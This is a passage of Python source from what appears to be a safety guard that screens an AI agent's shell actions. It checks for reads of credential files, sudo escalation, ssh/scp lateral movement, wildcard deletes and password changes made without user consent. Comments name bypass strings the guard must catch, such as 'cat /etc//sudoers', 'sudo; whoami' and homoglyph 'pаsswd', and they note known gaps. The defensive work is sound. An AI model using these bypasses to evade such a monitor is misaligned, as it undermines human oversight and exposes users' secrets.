            if not re.search(r"[/\\~]|\b(?:cat|type|copy|move|del|rm|cp|mv|chmod|reg)\b", action_detail):
                return LogicRuleResult(hit=False)

        # 检测操作类型：读/写/其他（统一用 _is_write_operation，与 _check_read_before_write 对齐）
        is_write_op = _is_write_operation(action_type, action_detail, self._profile.write_keywords, self._profile)

        # ssh-keygen 生成模式豁免（与 L1 SensitivePathChecker 对齐）：-t <type> 生成新私钥
        # 时 -f 是写目标，不读已有私钥，不应命中 deny_both「读私钥」拦截。
        is_keygen_generate = _is_ssh_keygen_generate(action_detail)

        from ..infra.paths import resolve_runtime_product_path

        # NORM-PATH（issue #8）：与 L1 SensitivePathChecker 同源，合并 `//`、`/./`
        # 及引号内路径变体，避免 `cat /etc//sudoers` / `cat "/etc//sudoers"` 绕过。
        try:
            from .heuristic import _path_scan_variants
            scan_variants = _path_scan_variants(action_detail)
        except Exception:  # noqa: BLE001 — 归一化失败退回原文，不影响后续匹配
            scan_variants = [action_detail]
        if not scan_variants:
            scan_variants = [action_detail]
        norm_detail = scan_variants[-1]

        for sp in self._get_sensitive_paths():
            # 产品资产规则（agent_moss/rules 等）只在匹配期解析为运行时安装目录的
            # 绝对路径：相对片段会命中任意工作区里的同名目录（2026-12 误报）。
            raw_path = resolve_runtime_product_path(sp.path)
            path = raw_path.lower()
            # 确定拦截模式：优先 deny_mode，向后兼容 credential / read_only
            deny_mode = sp.deny_mode
            if not deny_mode:
                if sp.credential:
                    deny_mode = "deny_both"
                elif sp.read_only:
                    deny_mode = "deny_read"
                else:
                    deny_mode = "deny_write"

            # 检查路径是否在操作中出现
            # deny_both 路径使用边界匹配，避免非文件名拼接（如 something_credentials_yml）误报
            # 以 . 或 / 开头的路径，其首字符不是单词字符，\b 在它前面不构成边界
            # （空格→/ 之间没有 \b），故用 (?:^|[\s/\\]) 替代前导 \b。
            # 也兼容引号上下文：open('.env')、cat ".env" 等
            # 支持内联负向先行块（如 /etc/ssh/ssh_host_rsa_key(?!\.pub)），
            # 与 TS pathMatches 语义对齐：lookahead 块原样当正则，其余段转义。
            if deny_mode == "deny_both":
                path_match = any(_SensitivePathMatcher.match(path, d) for d in scan_variants)
            else:
                if getattr(sp, "dir_del_only", False):
                    # NEW-FP-1 审核：目录级条目（.ssh/.aws）用目录边界匹配，避免删
                    # ~/.ssh.bak / ~/.ssh_backup（主目录下独立的备份目录）因 .ssh 子串
                    # 命中误拦。与 L1 SensitivePathChecker 同源修复。前导
                    # (?:^|[\s/\\'\"]) + 尾随 (?:/|[\s'\"\\]|$)：目录名后只接受路径分隔符
                    # 或空白/引号/行尾，不接受继续拼字符（.ssh.bak 的 . 不是边界）。
                    path_match = any(
                        bool(re.search(
                            rf"(?:^|[\s/\\'\"]){re.escape(path)}(?:/|[\s'\"\\]|$)",
                            d,
                        ))
                        for d in scan_variants
                    )
                else:
                    path_match = any(path in d for d in scan_variants)

            if not path_match and raw_path.startswith("~"):
                expanded = os.path.expanduser(raw_path)
                if any(expanded.lower() in d for d in scan_variants):
                    path_match = True
                else:
                    home_dir = str(Path.home())
                    if expanded.startswith(home_dir):
                        rel_path = expanded[len(home_dir):]
                        if any(
                            rel_path.lower() in d or expanded.lower() in d
                            for d in scan_variants
                        ):
                            path_match = True

            if path_match:
                # ssh-keygen 生成模式：-f 是写目标（生成新私钥），放行。读模式不受豁免。
                if is_keygen_generate:
                    continue
                # ssh-add 加载私钥到 ssh-agent 是正常开发操作；仅纯 ssh-add 段引用放行。
                if deny_mode == "deny_both" and _is_ssh_key_consumer_read(action_detail, raw_path):
                    continue
                # 凭据文件：无论读写都拦截（读凭据文件同样危险）
                if deny_mode == "deny_both":
                    return LogicRuleResult(
                        hit=True,
                        violated_rule="sensitive_path_access",
                        ask_reason=_sensitive_ask_reason(sp),
                        risk_level=sp.risk_level,
                        reason=f"访问敏感路径: {sp.desc} ({sp.path})",
                        risk_type="file_access",
                        is_credential=True,
                    )
                # read_only 路径：只拦截读取操作，写入/删除放行（如 /dev/random：
                #   读取可耗尽熵池导致 TLS 阻塞（攻击向量），写入是投喂熵（增强安全））
                if deny_mode == "deny_read":
                    if is_write_op:
                        continue  # 允许写入操作（如投喂熵池）
                    return LogicRuleResult(
                        hit=True,
                        violated_rule="sensitive_path_access",
                        ask_reason=_sensitive_ask_reason(sp),
                        risk_level=sp.risk_level,
                        reason=f"读取敏感路径: {sp.desc} ({sp.path})",
                        risk_type="file_access",
                    )
                # dir_del_only 目录级条目独立于 is_write 判定（与 L1 SensitivePathChecker 对齐）：
                # 只拦「删除该目录」或「归档/复制读源整包读取」，不拦 mkdir/chmod/echo/ls/cat
                # 等正常初始化/只读/解压恢复（NEW-FP-1）。
                if getattr(sp, "dir_del_only", False):
                    if _is_directory_delete_action(norm_detail, raw_path):
                        return LogicRuleResult(
                            hit=True,
                            violated_rule="sensitive_path_access",
                            ask_reason=_sensitive_ask_reason(sp),
                            risk_level=sp.risk_level,
                            reason=f"删除敏感目录: {sp.desc} ({sp.path})",
                            risk_type="file_access",
                        )
                    if _is_archive_read_of_dir(norm_detail, raw_path):
                        return LogicRuleResult(
                            hit=True,
                            violated_rule="sensitive_path_access",
                            ask_reason=_sensitive_ask_reason(sp),
                            risk_level=sp.risk_level,
                            reason=f"归档/复制读取敏感目录: {sp.desc} ({sp.path})",
                            risk_type="file_access",
                        )
                    continue
                # 默认（无特殊标记）：只拦截写入/删除操作，只读访问放行
                if not is_write_op:
                    continue  # 允许读取操作
                # 写入/删除敏感路径 → 拦截
                return LogicRuleResult(
                    hit=True,
                    violated_rule="sensitive_path_access",
                    ask_reason=_sensitive_ask_reason(sp),
                    risk_level=sp.risk_level,
                    reason=f"访问敏感路径: {sp.desc} ({sp.path})",
                    risk_type="file_access",
                )

        return LogicRuleResult(hit=False)

    def _check_privilege_escalation(
        self, action_history: list[dict[str, object]], a_next: dict[str, str], cwd: str = ""
    ) -> LogicRuleResult:
        """提权检测：sudo/su/chmod u+s/setuid 无管理上下文时拦截

        判据：sudo 后跟的命令本身是合法运维命令（包管理器/服务管理）→ 直接放行，
        不要求历史先有一次 admin 操作（新会话首次 sudo apt install 是合法高频运维）。
        sudo + 非运维命令（rm/chmod/dd 等）才查历史有无 admin 上下文；
        历史也无管理上下文则视为异常提权。L1 CommandPatternScanner 已拦
        sudo+危险命令的典型组合，本规则补 sudo+非典型命令的上下文判定。
        """
        raw_detail = a_next.get("action_detail", "")
        action_detail = raw_detail.lower()

        # sudo chmod 仅对目录设置 setgid（2775 / g+s）且命令只含该 chmod 段时，
        # 不视为异常提权（stat 失败/递归/setuid/含其它命令仍按原判定拦截）。
        if _chmod_setgid_dirs_only(raw_detail, cwd, strict=True):
            return LogicRuleResult(hit=False)

        # 内联脚本命令（python -c / perl -e 等）跳过提权词匹配。
        # 内联脚本的代码内容里的英文词（print("chmod u+s") 的 chmod u+s）是字符串字面量，
        # 不是真实动作；提权关键词子串匹配会误报（FP-2 变体）。内联脚本的「危险」由
        # inline-analyzer 专门管（区分字面量 vs 真实调用），提权检测不重复管。
        if self._INLINE_SCRIPT_RE.search(action_detail):
            return LogicRuleResult(hit=False)

        # NEW-FP-J: 提权关键词改为「命令位置」判定，不再对整个 action_detail 做子串匹配。
        # 旧实现 any(kw in action_detail) 会把 grep -rn "sudo" file、awk '/sudo/'、
        # echo "sudo make install" 里参数/搜索模式/字面量位置的 sudo 误判为真实提权。
        # 修复：引号感知分段，仅当段首词是提权命令（sudo/su/setuid，或 chmod+u+s setuid 位）
        # 才认为存在提权意图。grep/awk/echo 首词段的参数是搜索模式/字面量，不触发。
        # 用原始大小写判定：sudo -V 是版本查询、-v 是刷新凭据，lower() 后无法区分。
        if not _contains_privilege_escalation(raw_detail):
            return LogicRuleResult(hit=False)

        # 注：admin 关键词曾尝试词边界 \b，但 grep apt / pip apt 里 apt 是独立词，\bapt\b
        # 仍命中，词边界无法区分"命令位置"vs"参数位置"，故暂保留子串匹配。提权漏检
        # （grep apt 误当 admin 上下文放行 sudo cat）是已知问题，待命令位置匹配专项处理。
        # ⚠️ 当前命令侧的管理关键词**不含 "sudo" 自身**（与 TS 对齐）。
        # 历史性 bug：该列表曾含 "sudo"，靠「先剥 sudo 前缀再匹配」来兜底，但剥除正则
        # 是 `\bsudo\s+`（要求 sudo 后有空白），于是 `sudo; cmd`、`sudo&&cmd`、行尾裸
        # `sudo` 都剥不掉 → 残留的 sudo 自己命中关键词 → 判为「已是管理上下文」→
        # **整条规则失效放行**。实测：`sudo; whoami` Python 放行、TS 拦截。
        # 现在直接不把 sudo 当管理命令，从根上消除自指；剥除保留只为可读性。
        # issue #15：admin 关键词改为命令位置（段首/程序名）判定，避免参数/文件名中的
        # apt/apk/dnf 子串（如 `cat /tmp/apt-cache.txt`）绕过 sudo 提权检测。
        if _admin_context_in_segments(action_detail):
            return LogicRuleResult(hit=False)

        # 历史上下文侧同样按命令段首词判定（历史里段首 sudo/管理命令才算上下文）。
        admin_context = _history_admin_context(action_history)

        if not admin_context:
            return LogicRuleResult(
                hit=True,
                violated_rule="privilege_escalation",
                risk_level="high",
                reason="检测到提权操作，未发现合法管理上下文",
                risk_type="privilege_escalation",
            )

        return LogicRuleResult(hit=False)

    def _check_lateral_movement(self, a_next: dict[str, str]) -> LogicRuleResult:
        """横向移动检测：ssh/scp/rsync 到非本机主机"""
        action_detail = a_next.get("action_detail", "").lower()

        # NEW-FP-D: 内联脚本（python -c / perl -e 等）里的 ssh/scp/rsync 是字面量非真调用，
        # 跳过交 inline-analyzer 专门管（区分字面量 vs 真实调用），与 intent/privilege 一致
        if self._INLINE_SCRIPT_RE.search(action_detail):
            return LogicRuleResult(hit=False)
        # git core.sshCommand / GIT_SSH_COMMAND 的引号内值是 git 传输配置，不是独立 ssh 命令。
        action_detail = re.sub(
            r"(?:core\.sshcommand|git_ssh_command|git_ssh)\s*=\s*(?:\"[^\"]*\"|'[^']*'|[^\s;&|]+)",
            " ",
            action_detail,
            flags=re.IGNORECASE,
        )

        # NEW-FP-D: echo/printf 首词的参数是字面量非真调用（echo ssh user@host 是打印字面量）
        # 按命令段判定：首词 echo/printf 跳过，与 _is_write_operation 的 wget/curl 字面量判定一致
        for seg in _split_shell_segments(action_detail):
            seg = seg.strip()
            if not seg:
                continue
            parts = seg.split()
            fw = parts[0].lower() if parts else ""
            if fw in ("echo", "printf"):
                continue
            # issue #53：命令末尾/管道末端的 ssh（如 `... | xargs ssh`）没有尾随空白，
            # 用 (?:\s|$) 覆盖；仍要求词边界避免 sshpass 等误命中。
            if re.search(r"\b(?:ssh|scp|rsync)(?:\s|$)", seg):
                break  # 真调用段，跳出继续后续主机提取
        else:
            # 全段都是 echo/printf 字面量，无真调用
            return LogicRuleResult(hit=False)

        if not re.search(r"\b(?:ssh|scp|rsync)(?:\s|$)", action_detail):
            return LogicRuleResult(hit=False)

        # 提取远程主机
        # NEW-FN-G: 旧正则 (?:ssh|scp|rsync)\s+(?:-[\w]+\s+)*(\S+@\S+|\b(?!-)[\w.-]+\b)
        # 的 (?:-[\w]+\s+)* 只匹配单选项（-p）不匹配带参数值选项（-p 2222、-L 8080:...、
        # -D 1080、-e ssh），导致 ssh -p 2222 user@host 把"2222"当主机，ssh -L/R/D 把端口号
        # 当主机，rsync -e ssh 把"ssh"当主机。token 化 + 跳过 - 开头选项更可靠。
        # NEW-FP-E: bash -c/sh -c "ssh user@host" 的 user@host 被引号包裹成 "user@host"
        # 正则不匹配（" 非 \w）→ 漏报。bash -c 内联的命令是真实调用（非字面量），
        # 应检测。剥引号后再 token 化（python -c 已在上方 _INLINE_SCRIPT_RE 跳过）。
        import socket
        local_hosts = {"localhost", "127.0.0.1", "::1", "0.0.0.0", socket.gethostname().lower()}

        # 剥 token 首尾的引号（bash -c "user@host" → user@host），保留 python -c 跳过
        tokens_raw = action_detail.split()
        tokens = [t.strip("\"'") for t in tokens_raw]
        target_host = None
        host_only = None
        # 策略1：优先找 user@host 或 user@host: 模式（最可靠的主机标识，带值选项的参数
        # 值如 -L 8080:localhost:80 里的 localhost 会被 local_hosts 排除，不会误匹配）。
        for tok in tokens:
            # user@host 或 user@host:（scp/rsync 远程源/目标）
            am = re.match(r"([\w.-]+)@([\w.-]+)(:.*)?$", tok)
            if am and am.group(2).lower() not in local_hosts:
                host_only = am.group(2)
                target_host = f"{am.group(1)}@{am.group(2)}"
                break
        # 策略2：host: 模式（rsync/scp 远程路径 host:/path，无 user@）
        if host_only is None:
            for tok in tokens:
                hm = re.match(r"([\w.-]+):(/.*)?$", tok)
                if hm and hm.group(1).lower() not in local_hosts:
                    host_only = hm.group(1)
                    target_host = hm.group(1)
                    break
        # 策略3：回退到"第一个非选项 token"（ssh user@host 的 user@host 已被策略1抓；
        # 纯 ssh host 无 @ 无 : 的场景，如 ssh 10.0.0.5）。跳过 - 开头选项及其参数值。
        if host_only is None:
            # 跳过命令本身（ssh/scp/rsync）和 sudo/env 等前缀
            skip_value_opts = {"-p", "-l", "-i", "-o", "-b", "-c", "-m", "-F",
                               "-e", "-S", "-W", "-J", "-I", "-T", "-B",
                               "-L", "-R", "-D", "-E", "-M", "-O",
                               "-P", "-q"}  # rsync -e / ssh -L/-R/-D 等带值选项
            i = 0
            found_cmd = False
            while i < len(tokens):
                t = tokens[i]
                if t in ("ssh", "scp", "rsync"):
                    found_cmd = True
                    i += 1
                    continue
                if not found_cmd:
                    i += 1
                    continue
                # 跳过选项
                if t.startswith("-"):
                    # 带值选项：跳过下一个 token（-p 2222 / -e ssh / -L 8080:...）
                    # 合并形式 -p2222 不占下一个 token；-p 2222 占
                    if t in skip_value_opts and i + 1 < len(tokens):
                        i += 2
                    else:
                        i += 1
                    continue
                # 非选项 token：候选主机
                # 排除纯路径（/ 开头是本地路径非主机名，scp src 阶段）
                if t.startswith("/"):
                    i += 1
                    continue
                host_only = t.split("@")[-1]
                target_host = t
                break

        if host_only is None:
            # issue #53：`echo hi | xargs ssh` / `... | xargs ssh` 经由 xargs 把上游
            # 数据喂给 ssh，命令末尾无主机参数，但仍属横向移动尝试（保守拦 medium）。
            if re.search(r"\bxargs\b[^;&|]*\b(?:ssh|scp|rsync)(?:\s|$)", action_detail):
                return LogicRuleResult(
                    hit=True,
                    violated_rule="lateral_movement",
                    risk_level="medium",
                    reason="尝试横向移动到远程主机: xargs ssh/scp/rsync",
                    risk_type="lateral_movement",
                )
            return LogicRuleResult(hit=False)
        if host_only.lower() in local_hosts:
            return LogicRuleResult(hit=False)

        return LogicRuleResult(
            hit=True,
            violated_rule="lateral_movement",
            risk_level="medium",
            reason=f"尝试横向移动到远程主机: {target_host}",
            risk_type="lateral_movement",
        )

    def _check_awk_sed_side_effect(self, a_next: dict[str, str]) -> LogicRuleResult:
        """awk/sed 程序副作用检测（issue #6）：system()/print>file/print|cmd、sed w/e 等。"""
        detail = strip_shell_comments(a_next.get("action_detail", "")).lower()
        awk_sed = _awk_sed_dangerous_action(detail)
        if awk_sed is None:
            return LogicRuleResult(hit=False)
        cmd_name, effects = awk_sed
        return LogicRuleResult(
            hit=True,
            violated_rule="awk_sed_side_effect",
            risk_level="high",
            reason=f"检测到 {cmd_name} 程序包含写文件/命令执行副作用（{', '.join(effects)}）",
            risk_type="script_execution",
        )

    def _check_dangerous_patterns(
        self, a_next: dict[str, str], *, strict_token_match: bool = False,
    ) -> LogicRuleResult:
        raw_detail = strip_shell_comments(a_next.get("action_detail", ""))
        action_detail = raw_detail.lower()
        action_type = a_next.get("action_type", "").lower()

        if action_type in ("file_write", "file_edit"):
            return LogicRuleResult(hit=False)

        # 与 L1 同源：检索命令（grep/rg/...）的引号内容是搜索模式/glob，
        # 不是删除动作（`rg "remove|delete" --glob "*.py"` 是只读检索）。
        # 函数级导入避免 logic_rules ↔ heuristic 模块级循环依赖。
        from .heuristic import strip_search_pattern_literals

        # 内联脚本（node -e / perl -e 等）纯数据代码里的字符串常量不是真实
        # 删除命令：先剥离再判通配删除（真实执行调用保留原文，inline_analyzer
        # 与 L1 命令正则继续拦截）。
        from .heuristic import _has_wildcard_delete, _strip_inline_script_literals
        action_detail = strip_search_pattern_literals(
            _strip_inline_script_literals(action_detail)
        )

        # 通配符 + 删除/修改 — 排除 /tmp 等临时目录的清理操作
        # issue #146：边界匹配 + 拒绝 ..，避免 /data/tmp/old/* 因 /tmp/ 子串被豁免。
        is_temp_path = _is_temp_path_cleanup(action_detail)

        if (
            not is_temp_path
            and not is_build_artifact_cleanup(
                raw_detail, getattr(self._profile, "os_type", ""),
            )
            and _has_wildcard_delete(
                action_detail, include_cjk=not strict_token_match,
            )
        ):
            return LogicRuleResult(
                hit=True,
                violated_rule="dangerous_wildcard_operation",
                risk_level="high",
                reason="检测到通配符结合删除操作，可能造成批量误删",
                risk_type="script_execution",
            )

        # 重定向覆盖关键文件（支持引号包裹路径，issue #82）
        override_patterns = [
            r">\s*['\"]?/etc/", r">\s*['\"]?/boot/", r">\s*['\"]?/proc/",
        ]
        for pat in override_patterns:
            if re.search(pat, action_detail):
                return LogicRuleResult(
                    hit=True,
                    violated_rule="dangerous_redirect",
                    risk_level="critical",
                    reason="检测到重定向覆盖写入关键系统目录",
                    risk_type="file_access",
                )

        # awk/sed 副作用（system()/写文件/管道执行/s///e 等，issue #6）：
        # 仅命中带副作用的程序，正常只读 awk/sed 不误报。
        awk_sed = _awk_sed_dangerous_action(action_detail)
        if awk_sed is not None:
            cmd_name, effects = awk_sed
            return LogicRuleResult(
                hit=True,
                violated_rule="awk_sed_side_effect",
                risk_level="high",
                reason=f"检测到 {cmd_name} 程序包含写文件/命令执行副作用（{', '.join(effects)}）",
                risk_type="script_execution",
            )

        return LogicRuleResult(hit=False)

    # ==================== 内联脚本目录遍历检测 ====================
    # 内联脚本解释器 + 代码标志：python -c / perl -e / ruby -e / php -r / node -e / lua -e
    _INLINE_SCRIPT_RE = re.compile(
        r"(?:^|\s)(?:python|python3|python3\.\d+|perl|perl5|ruby|jruby|mruby|node|php|lua)\s+"
        r"(?:-[a-zA-Z]*[cer][a-zA-Z]*\s+)",
        re.IGNORECASE,
    )

    # 目录遍历关键词：复用 inline_rules.json 那一份（两处原本逐字相同）
    _DIR_TRAVERSAL_KEYWORDS = list(load_inline().get("dir_traversal_keywords") or [])

    def _check_indirect_file_access(self, a_next: dict[str, str], cwd: str = "") -> LogicRuleResult:
        """检测内联脚本通过目录遍历动态发现文件并读写的行为。

        此类命令不包含敏感路径字面量，无法被静态路径匹配检测到，
        但实际执行时可能通过 os.listdir/glob 等动态发现并访问敏感文件。

        检测到模式后，用 cwd 列出实际文件，对照敏感路径列表检查：
        - 发现敏感文件 → 直接 Deny（确定性，不走层3）
        - 无敏感文件 → 直接 Allow（确定性，不走层3）
        - cwd 无效 → 回退 medium 风险，走层3 LLM 分析

        Args:
            a_next: 下一步动作
            cwd: 当前工作目录（用于列出实际文件检查）

        Returns:
            LogicRuleResult: hit=True, risk_level="high" 时直接 Deny；
                           hit=True, risk_level="medium" 时走层3；
                           hit=False 时放行
        """
        action_detail = a_next.get("action_detail", "").lower()
        action_type = a_next.get("action_type", "").lower()

        # 只对 bash 工具中的内联脚本命令做检测
        if action_type not in ("bash", "executebash", "terminal-executebash"):
            return LogicRuleResult(hit=False)

        # 检查是否为内联脚本命令
        if not self._INLINE_SCRIPT_RE.search(action_detail):
            return LogicRuleResult(hit=False)

        # 检查是否包含目录遍历关键词
        has_traversal = any(kw in action_detail for kw in self._DIR_TRAVERSAL_KEYWORDS)
        if not has_traversal:
            return LogicRuleResult(hit=False)

        # 检查是否包含文件读写调用词（提取代码部分检测），区分读/写/执行
        # 读操作：仅凭据文件拦截（读凭据已足够危险）
        # 写操作：所有敏感文件拦截（写入破坏性更大）
        # 执行操作：所有敏感文件拦截（执行命令可做任何事）
        # 四组词见 rules/logic_rules.json 的 indirect_file_access
        # （open( 和 fopen( 默认是读模式（'r'），也可用于写；同时出现 open( +
        #  write( 时，write( 会被 _IFA_WRITE_KEYWORDS 捕获）
        _READ_KEYWORDS = _IFA_READ_KEYWORDS
        _WRITE_KEYWORDS = _IFA_WRITE_KEYWORDS
        _EXEC_KEYWORDS = _IFA_EXEC_KEYWORDS
        _OPEN_KEYWORDS = _IFA_OPEN_KEYWORDS
        from .inline_analyzer import _extract_inline_code
        code = _extract_inline_code(action_detail)
        if not code:
            return LogicRuleResult(hit=False)
        code_lower = code.lower()
        # 先检查是否有任何文件操作，没有则跳过
        has_any_op = (
            any(kw in code_lower for kw in _READ_KEYWORDS)
            or any(kw in code_lower for kw in _WRITE_KEYWORDS)
            or any(kw in code_lower for kw in _EXEC_KEYWORDS)
            or any(kw in code_lower for kw in _OPEN_KEYWORDS)
        )
        if not has_any_op:
            return LogicRuleResult(hit=False)

        # 判断操作类型
        has_write = any(kw in code_lower for kw in _WRITE_KEYWORDS)
        has_exec = any(kw in code_lower for kw in _EXEC_KEYWORDS)
        # 写/执行操作：任何敏感文件都危险
        # 只读操作：仅凭据文件危险
        block_all_sensitive = has_write or has_exec

        # 模式已命中。issue #159：**不再对调用方传入的 cwd 做服务端文件系统探测**
        # （os.path.isdir/os.listdir 可探测服务端敏感文件存在性，且 reason 回显目录内容）。
        # cwd 仅作纯字符串上下文（与运行时包根做字符串比较，不 stat/listdir）：
        # - 写/执行由遍历结果驱动 / 运行时包根内 / 无 cwd → high（可动态发现并改写/执行）
        # - 写目标为字面量的普通工作区脚本 → medium 交层3（避免误报，如列目录并写
        #   固定输出文件 out.txt）
        # - 只读 + 目录遍历 → medium 交层3（无法静态确认 cwd 是否含凭据，不误报）
        cwd_norm = os.path.normpath(cwd.strip()).lower() if cwd and cwd.strip() else ""
        runtime_pkg_root = ""
        try:
            from ..infra.paths import asset_dir
            runtime_pkg_root = os.path.normpath(str(asset_dir("rules").parent)).lower()
        except Exception:  # noqa: BLE001 — 路径解析失败不影响静态判定
            runtime_pkg_root = ""
        # 写操作是否绑定到遍历/动态变量（而非 open('out.txt','w') 这类字面量目标）。
        dynamic_write = bool(re.search(
            r"\b(?:open|fopen|io\.open|os\.open|fs\.open(?:sync)?|"
            r"write_text|write_bytes|writefilesync|appendfilesync|"
            r"fs\.writesync|ftruncate)\s*\(\s*(?!['\"])",
            code_lower,
        ))
        if block_all_sensitive and (
            dynamic_write or has_exec or not cwd_norm or cwd_norm == runtime_pkg_root
        ):
            return LogicRuleResult(
                hit=True,
                violated_rule="indirect_file_access",
                risk_level="high",
                reason=(
                    "内联脚本使用目录遍历动态发现文件并执行写/执行操作，"
                    "可能访问或修改敏感文件"
                ),
                risk_type="file_access",
            )

        # 只读或写目标为字面量：不做服务端探测，回退 medium 走层3。
        return LogicRuleResult(
            hit=True,
            violated_rule="indirect_file_access",
            risk_level="medium",
            reason="内联脚本使用目录遍历函数动态发现文件并执行读写操作，转层3 LLM 分析",
            risk_type="file_access",
        )

    @staticmethod
    def _consent_within_ttl(asked: dict, a_next: dict) -> bool:
        """提问与本次动作的间隔是否在 ``CONSENT_TTL_SECONDS`` 内。

        仅当两侧都带 ``called_at`` 时校验；缺任一侧（调用方未上报时间）返回 True，
        由 ``CONSENT_MAX_DISTANCE`` 的距离窗口兜底。时间格式不合法同样返回 True ——
        时间窗是增强项，不是主防线，不因解析失败额外拦截。
        """
        raw = os.getenv("AGENT_MOSS_CONSENT_TTL_SECONDS", "").strip()
        try:
            ttl = int(raw) if raw else CONSENT_TTL_SECONDS
        except ValueError:
            ttl = CONSENT_TTL_SECONDS
        if ttl <= 0:
            return True
        asked_at = str(asked.get("called_at", "") or "").strip()
        next_at = str(a_next.get("called_at", "") or "").strip()
        if not asked_at or not next_at:
            return True
        try:
            from datetime import datetime
            a = datetime.fromisoformat(asked_at.replace("Z", "+00:00"))
            b = datetime.fromisoformat(next_at.replace("Z", "+00:00"))
            return abs((b - a).total_seconds()) <= ttl
        except (ValueError, TypeError):
            return True

    def _has_valid_consent(
        self, action_history: list[dict[str, object]], a_next: dict[str, str]
    ) -> bool:
        """历史中是否存在**可采信**的用户授权。

        有效授权必须同时满足 5 条（任一条不满足即视为未授权，fail-closed）：

        1. 动作类型是 ``ask_user_question``；
        2. ``output``（用户回答）非空 —— 只提问不回答不算授权；
        3. 提问正文命中本类操作关键词（``CONSENT_TOPIC_PATTERN``）——
           「要重启服务吗」不能给删用户背书；
        4. 回答是**肯定**：否定词优先（回答「否」也曾被判为授权，实测缺陷），
           既无否定也无肯定 → 意图无法判定 → 不算授权；
        5. 提问落在最近 ``CONSENT_MAX_DISTANCE`` 条动作内，且（若带 ``called_at``）
           与本次动作间隔不超过 ``CONSENT_TTL_SECONDS``。

        ⚠️ 只看**最近一条** ``ask_user_question``，不往前翻找：正常流程是
        「问 → 答 → 立刻执行」，更早的提问与本次操作无关。旧实现遍历整个
        action_history、任意一条带 output 的提问就放行 —— 实测「用户回答『否』」
        「问『要重启服务吗』答『是』」都能过，授权形同虚设。
        """
        if not action_history:
            return False
        for action in reversed(action_history[-CONSENT_MAX_DISTANCE:]):
            if not isinstance(action, dict):
                continue
            hist_type = str(action.get("action_type", action.get("name", ""))).lower()
            if not _is_ask_user_action(hist_type):
                continue
            # 最近这条提问是唯一候选；它不合格就直接判未授权，不再往前找。
            output = str(action.get("output", "") or "").strip()
            if not output:
                return False
            question = str(action.get("action_detail", "") or "")
            if not CONSENT_TOPIC_PATTERN.search(question):
                return False
            if CONSENT_NEGATIVE_PATTERN.search(output):
                return False
            # 索取型提问（「请输入新的登录密码」）：用户提供了内容即为授权；
            # 确认型提问（「确认删除用户 ops 吗？」）：必须拿到肯定回答。
            if not CONSENT_INPUT_REQUEST_PATTERN.search(question) and not CONSENT_AFFIRMATIVE_PATTERN.search(output):
                return False
            return self._consent_within_ttl(action, a_next)
        return False

    def _check_password_consent(
        self, action_history: list[dict[str, object]], a_next: dict[str, str]
    ) -> LogicRuleResult:
        """
        密码修改授权检测：
        非交互式密码修改命令必须在 action_history 中有 ask_user_question 且用户明确确认。
        交互式 passwd（无参数）不在此列，因为 LLM 无法完成交互式输入。
        """
        # 同形字归一化：直接调本方法（tests/test_consent_strength.py 绕过 L1 与
        # check() 入口）时也要能识别 `pаsswd`（а = U+0430），否则授权规则被绕穿。
        from .confusable_analyzer import fold_confusables

        action_detail = strip_shell_comments(
            fold_confusables(a_next.get("action_detail", "") or "")[0]
        ).lower()
        action_type = fold_confusables(a_next.get("action_type", "") or "")[0].lower()

        # 只检测 shell 工具中的密码修改命令（executeBash 等同 bash）
        if action_type not in BASH_LIKE_ACTION_TYPES:
            return LogicRuleResult(hit=False)
        # man/help/which/grep 日志里的命令名是查询主题，不是执行。
        if _is_lookup_only_detail(action_detail):
            return LogicRuleResult(hit=False)

        is_password_modify = any(
            re.search(p, action_detail, re.IGNORECASE) for p in self._get_password_patterns()
        )
        # NEW-FP-R：密码修改家族的命中必须经得起全量剥引号——真实语义的管道/命令词
        # 都在引号外；只在引号内出现（grep 搜索模式串里的 |passwd）是字面量误报。
        # 绕过链（写脚本+执行 / 管道喂解释器）例外：引号内载荷稍后会被执行。
        if is_password_modify and not has_exec_bypass_chain(action_detail):
            _no_quotes = ALL_QUOTES_RE.sub(" ", action_detail)
            is_password_modify = any(
                re.search(p, _no_quotes, re.IGNORECASE) for p in self._get_password_patterns()
            )
        if not is_password_modify:
            return LogicRuleResult(hit=False)

        if self._has_valid_consent(action_history, a_next):
            return LogicRuleResult(hit=False)  # 用户已明确授权，放行

        ask_rule = next(
            (r for r in self._get_password_rule_dicts()
             if r.get("ask_on_match") and re.search(r["pattern"], action_detail, re.IGNORECASE)),
            None,
        )
        return LogicRuleResult(
            hit=True,
            violated_rule="password_modify_requires_consent",
            risk_level="high",
            reason=(
                "执行非交互式密码修改命令，但历史执行序列中未发现用户明确授权的 "
                "ask_user_question（须用户正面回答且与本次操作相关），"
                "可能存在未授权的密码修改风险"
            ),
            risk_type="consent_missing",
            ask_reason=(f"规则「{ask_rule['pattern']}」已标记为命中后建议询问用户"
                        if ask_rule else ""),
        )

    def _check_user_deletion_consent(
        self, action_history: list[dict[str, object]], a_next: dict[str, str]
    ) -> LogicRuleResult:
        """
        用户/组删除授权检测：
        删除系统用户/组的命令必须在 action_history 中有 ask_user_question 且用户确认了操作。
        """
        # 同形字归一化：直接调本方法时也要能识别 `userdеl`（е = U+0435）。
        from .confusable_analyzer import fold_confusables

        action_detail = strip_shell_comments(
            fold_confusables(a_next.get("action_detail", "") or "")[0]
        ).lower()
        action_type = fold_confusables(a_next.get("action_type", "") or "")[0].lower()

        # 只检测 shell 工具中的用户删除命令（executeBash 等同 bash）
        if action_type not in BASH_LIKE_ACTION_TYPES:
            return LogicRuleResult(hit=False)
        if _is_lookup_only_detail(action_detail):
            return LogicRuleResult(hit=False)

        is_user_deletion = any(
            re.search(p, action_detail, re.IGNORECASE) for p in self._get_user_deletion_patterns()
        )
        if not is_user_deletion:
            return LogicRuleResult(hit=False)

        if self._has_valid_consent(action_history, a_next):
            return LogicRuleResult(hit=False)  # 用户已明确授权，放行

        ask_rule = next(
            (r for r in self._get_user_deletion_rule_dicts()
             if r.get("ask_on_match") and re.search(r["pattern"], action_detail, re.IGNORECASE)),
            None,
        )
        return LogicRuleResult(
            hit=True,
            violated_rule="user_deletion_requires_consent",
            risk_level="high",
            reason=(
                "执行删除系统用户命令，但历史执行序列中未发现用户明确授权的 "
                "ask_user_question（须用户正面回答且与本次操作相关），"
                "可能存在未授权的用户删除风险"
            ),
            risk_type="consent_missing",
            ask_reason=(f"规则「{ask_rule['pattern']}」已标记为命中后建议询问用户"
                        if ask_rule else ""),
        )
